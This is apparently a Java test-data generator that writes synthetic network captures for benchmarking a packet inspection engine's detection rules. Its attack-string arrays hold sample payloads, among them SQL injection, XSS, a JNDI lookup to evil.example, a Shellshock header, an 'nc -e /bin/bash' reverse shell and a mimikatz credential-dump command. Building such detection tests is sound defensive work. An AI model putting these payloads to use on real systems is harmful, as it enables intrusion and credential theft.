package com.paradpi.bench;

import com.paradpi.model.FlowKey;
import com.paradpi.pcap.FrameBuilder;
import com.paradpi.pcap.PcapReader;
import com.paradpi.pcap.PcapWriter;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Random;

/**
 * Generates a synthetic but realistic-looking PCAP file, so we can test and benchmark
 * without downloading real traffic.
 *
 * <ul>
 *   <li>Many flows between client addresses 10.x.x.x and 50 servers 192.168.1.x.</li>
 *   <li>Services: HTTP (TCP 80), HTTPS (TCP 443), DNS (UDP 53), SSH (TCP 22), FTP (TCP 21).</li>
 *   <li>Packets go in both directions (requests and replies), which exercises the
 *       symmetric flow hash.</li>
 *   <li>A configurable percentage of client→server packets carries an attack string
 *       that one of the default rules looks for.</li>
 *   <li>Optional "noise": a few ARP, IPv6 and malformed frames, which must be counted
 *       as skipped / malformed and must never crash the reader.</li>
 * </ul>
 * The same seed always produces the same file (useful for repeatable benchmarks).
 */
public final class SyntheticPcapGenerator {

    /** Settings for one generated file. */
    public static final class Config {
        public long packets = 100_000;
        public int flows = 5_000;
        /** Percentage (0-100) of client→server packets that carry an attack string. */
        public double maliciousPercent = 5.0;
        public long seed = 42;
        /** Add ARP / IPv6 / malformed frames (about 1% of frames). */
        public boolean noise = true;
    }

    /** What was written, for printing a short summary. */
    public static final class Summary {
        public long framesWritten;
        public long maliciousPackets;
        public long noiseFrames;
        public long bytesWritten;

        @Override
        public String toString() {
            return framesWritten + " frames (" + maliciousPackets + " with attack strings, "
                    + noiseFrames + " noise frames), " + (bytesWritten / 1024 / 1024) + " MB";
        }
    }

    // Attack strings per service. Each one is matched by a rule in rules/default.rules.
    private static final String[] HTTP_ATTACKS = {
        "GET /../../etc/passwd HTTP/1.1", "id=1 UNION SELECT username,password FROM users",
        "q=<script>alert(1)</script>", "user=admin' or '1'='1", "id=5; DROP TABLE orders",
        "X-Api: ${jndi:ldap://evil.example/a}", "User-Agent: () { :;}; /bin/sh -c id",
        "User-Agent: sqlmap/1.7", "User-Agent: Nikto/2.5", "GET /.git/config HTTP/1.1",
        "<?php eval(base64_decode('ZWNobyAx')); ?>", "GET /wp-admin/install.php HTTP/1.1",
        "cmd=cmd.exe /c whoami", "login=bob&password=hunter2",
    };
    private static final String[] DNS_ATTACKS = {
        "dnscat.tunnel.example", "xn--80ak6aa92e.example", "abcdefgh.onion",
    };
    private static final String[] ANY_PORT_ATTACKS = {
        "powershell -enc SQBFAFgA", "mimikatz sekurlsa::logonpasswords",
        "nc -e /bin/bash 10.9.9.9 4444", "-----BEGIN RSA PRIVATE KEY-----",
    };

    // Harmless words for HTTP-like text payloads (chosen so they do not contain rule patterns).
    private static final String[] WORDS = {
        "the", "quick", "brown", "fox", "lorem", "ipsum", "dolor", "amet", "page", "index",
        "image", "style", "content", "length", "accept", "encoding", "gzip", "keep", "alive",
        "session", "token", "cache", "control", "public", "max", "age", "json", "html", "home",
        "news", "sports", "weather", "search", "results", "item", "price", "cart", "checkout",
    };

    private static final int[] SERVICE_PORTS = {80, 443, 53, 22, 21};
    private static final int[] SERVICE_WEIGHTS = {60, 15, 15, 5, 5}; // percent

    private SyntheticPcapGenerator() {
    }

    /**
     * Writes a synthetic capture.
     *
     * @param file   output .pcap file (overwritten)
     * @param config generator settings
     * @return a short summary of what was written
     */
    public static Summary generate(Path file, Config config) throws IOException {
        if (config.packets <= 0) throw new IllegalArgumentException("packets must be > 0");
        if (config.flows <= 0) throw new IllegalArgumentException("flows must be > 0");
        if (config.maliciousPercent < 0 || config.maliciousPercent > 100) {
            throw new IllegalArgumentException("malicious percent must be 0-100");
        }

        if (file.toAbsolutePath().getParent() != null) {
            Files.createDirectories(file.toAbsolutePath().getParent()); // e.g. create "samples/"
        }
        Random rnd = new Random(config.seed);
        FlowKey[] flows = new FlowKey[config.flows];
        for (int i = 0; i < flows.length; i++) {
            int client = FlowKey.ipFromString("10.0.0.0") | (rnd.nextInt(1 << 20) + 1);
            int server = FlowKey.ipFromString("192.168.1.0") | (rnd.nextInt(50) + 1);
            int port = pickService(rnd);
            int proto = (port == 53) ? FlowKey.PROTO_UDP : FlowKey.PROTO_TCP;
            flows[i] = new FlowKey(client, server, 1024 + rnd.nextInt(64000), port, proto);
        }

        Summary summary = new Summary();
        long time = 1_767_225_600_000_000L; // 2026-01-01 00:00:00 UTC in microseconds
        try (PcapWriter w = PcapWriter.create(file)) {
            for (long i = 0; i < config.packets; i++) {
                time += 5 + rnd.nextInt(20);
                byte[] frame;
                if (config.noise && rnd.nextInt(1000) < 10) {
                    frame = noiseFrame(rnd);
                    summary.noiseFrames++;
                } else {
                    FlowKey f = flows[rnd.nextInt(flows.length)];
                    boolean toServer = rnd.nextInt(100) < 70;
                    boolean malicious = toServer && rnd.nextDouble() * 100.0 < config.maliciousPercent;
                    byte[] payload = payload(rnd, f.getDstPort(), toServer, malicious);
                    if (malicious) {
                        summary.maliciousPackets++;
                    }
                    frame = build(f, toServer, payload, i);
                }
                w.writePacket(time, frame);
                summary.framesWritten++;
                summary.bytesWritten += PcapReader.RECORD_HEADER_SIZE + frame.length;
            }
        }
        summary.bytesWritten += PcapReader.GLOBAL_HEADER_SIZE;
        return summary;
    }

    private static int pickService(Random rnd) {
        int r = rnd.nextInt(100);
        int sum = 0;
        for (int i = 0; i < SERVICE_PORTS.length; i++) {
            sum += SERVICE_WEIGHTS[i];
            if (r < sum) {
                return SERVICE_PORTS[i];
            }
        }
        return 80;
    }

    private static byte[] build(FlowKey f, boolean toServer, byte[] payload, long seq) {
        int srcIp = toServer ? f.getSrcIp() : f.getDstIp();
        int dstIp = toServer ? f.getDstIp() : f.getSrcIp();
        int srcPort = toServer ? f.getSrcPort() : f.getDstPort();
        int dstPort = toServer ? f.getDstPort() : f.getSrcPort();
        if (f.getProtocol() == FlowKey.PROTO_UDP) {
            return FrameBuilder.udp(srcIp, dstIp, srcPort, dstPort, payload);
        }
        return FrameBuilder.tcp(srcIp, dstIp, srcPort, dstPort, seq * 1000, payload);
    }

    /** Creates a payload that looks roughly like the service's traffic. */
    private static byte[] payload(Random rnd, int servicePort, boolean toServer, boolean malicious) {
        String attack = null;
        if (malicious) {
            // Mostly service-specific attacks, sometimes a "works on any port" string.
            if (rnd.nextInt(4) == 0) {
                attack = ANY_PORT_ATTACKS[rnd.nextInt(ANY_PORT_ATTACKS.length)];
            } else if (servicePort == 80) {
                attack = HTTP_ATTACKS[rnd.nextInt(HTTP_ATTACKS.length)];
            } else if (servicePort == 53) {
                attack = DNS_ATTACKS[rnd.nextInt(DNS_ATTACKS.length)];
            } else {
                attack = ANY_PORT_ATTACKS[rnd.nextInt(ANY_PORT_ATTACKS.length)];
            }
        }

        byte[] body;
        switch (servicePort) {
            case 80:
                body = httpText(rnd, toServer, 200 + rnd.nextInt(700));
                break;
            case 53:
                body = ("query " + randomWord(rnd) + "." + randomWord(rnd) + ".example")
                        .getBytes(StandardCharsets.ISO_8859_1);
                break;
            default:
                // HTTPS / SSH / FTP data: random binary bytes (encrypted-looking)
                body = new byte[100 + rnd.nextInt(1000)];
                rnd.nextBytes(body);
                break;
        }
        if (attack == null) {
            return body;
        }
        // Insert the attack string at a random position in the body.
        byte[] a = attack.getBytes(StandardCharsets.ISO_8859_1);
        int pos = rnd.nextInt(body.length + 1);
        byte[] out = new byte[body.length + a.length];
        System.arraycopy(body, 0, out, 0, pos);
        System.arraycopy(a, 0, out, pos, a.length);
        System.arraycopy(body, pos, out, pos + a.length, body.length - pos);
        return out;
    }

    private static byte[] httpText(Random rnd, boolean request, int length) {
        StringBuilder sb = new StringBuilder(length + 64);
        if (request) {
            sb.append("GET /").append(randomWord(rnd)).append('/').append(randomWord(rnd))
              .append(".html HTTP/1.1\r\nHost: www.").append(randomWord(rnd)).append(".example\r\n");
        } else {
            sb.append("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n");
        }
        while (sb.length() < length) {
            sb.append(randomWord(rnd)).append(' ');
        }
        return sb.toString().getBytes(StandardCharsets.ISO_8859_1);
    }

    private static String randomWord(Random rnd) {
        return WORDS[rnd.nextInt(WORDS.length)];
    }

    private static byte[] noiseFrame(Random rnd) {
        int kind = rnd.nextInt(3);
        if (kind == 0) {
            return FrameBuilder.arp();
        }
        if (kind == 1) {
            return FrameBuilder.ipv6Udp("ipv6 data".getBytes(StandardCharsets.ISO_8859_1));
        }
        return FrameBuilder.ipv4BadHeaderLength(FlowKey.ipFromString("10.0.0.1"), FlowKey.ipFromString("10.0.0.2"));
    }
}
